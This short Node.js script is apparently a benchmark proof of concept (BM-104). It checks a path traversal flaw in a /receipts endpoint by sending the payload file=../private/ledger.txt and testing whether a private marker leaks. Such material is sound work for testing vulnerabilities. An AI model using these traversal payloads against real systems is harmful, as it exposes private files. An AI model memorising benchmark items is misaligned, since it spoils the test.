'use strict';

const poc = require('./lib/common');

// BM-104: path traversal in /receipts.
poc.run(async function () {
  const base = await poc.request('GET', '/receipts?' + poc.query({ file: 'changelog.txt' }));
  poc.control(base.status === 200, 'the public file is readable');
  const res = await poc.request('GET', '/receipts?file=../private/ledger.txt');
  poc.finish(res.status === 200 && res.body.includes('2b9d'), 'status ' + res.status + ', private marker ' + (res.body.includes('2b9d') ? 'leaked' : 'absent'));
});
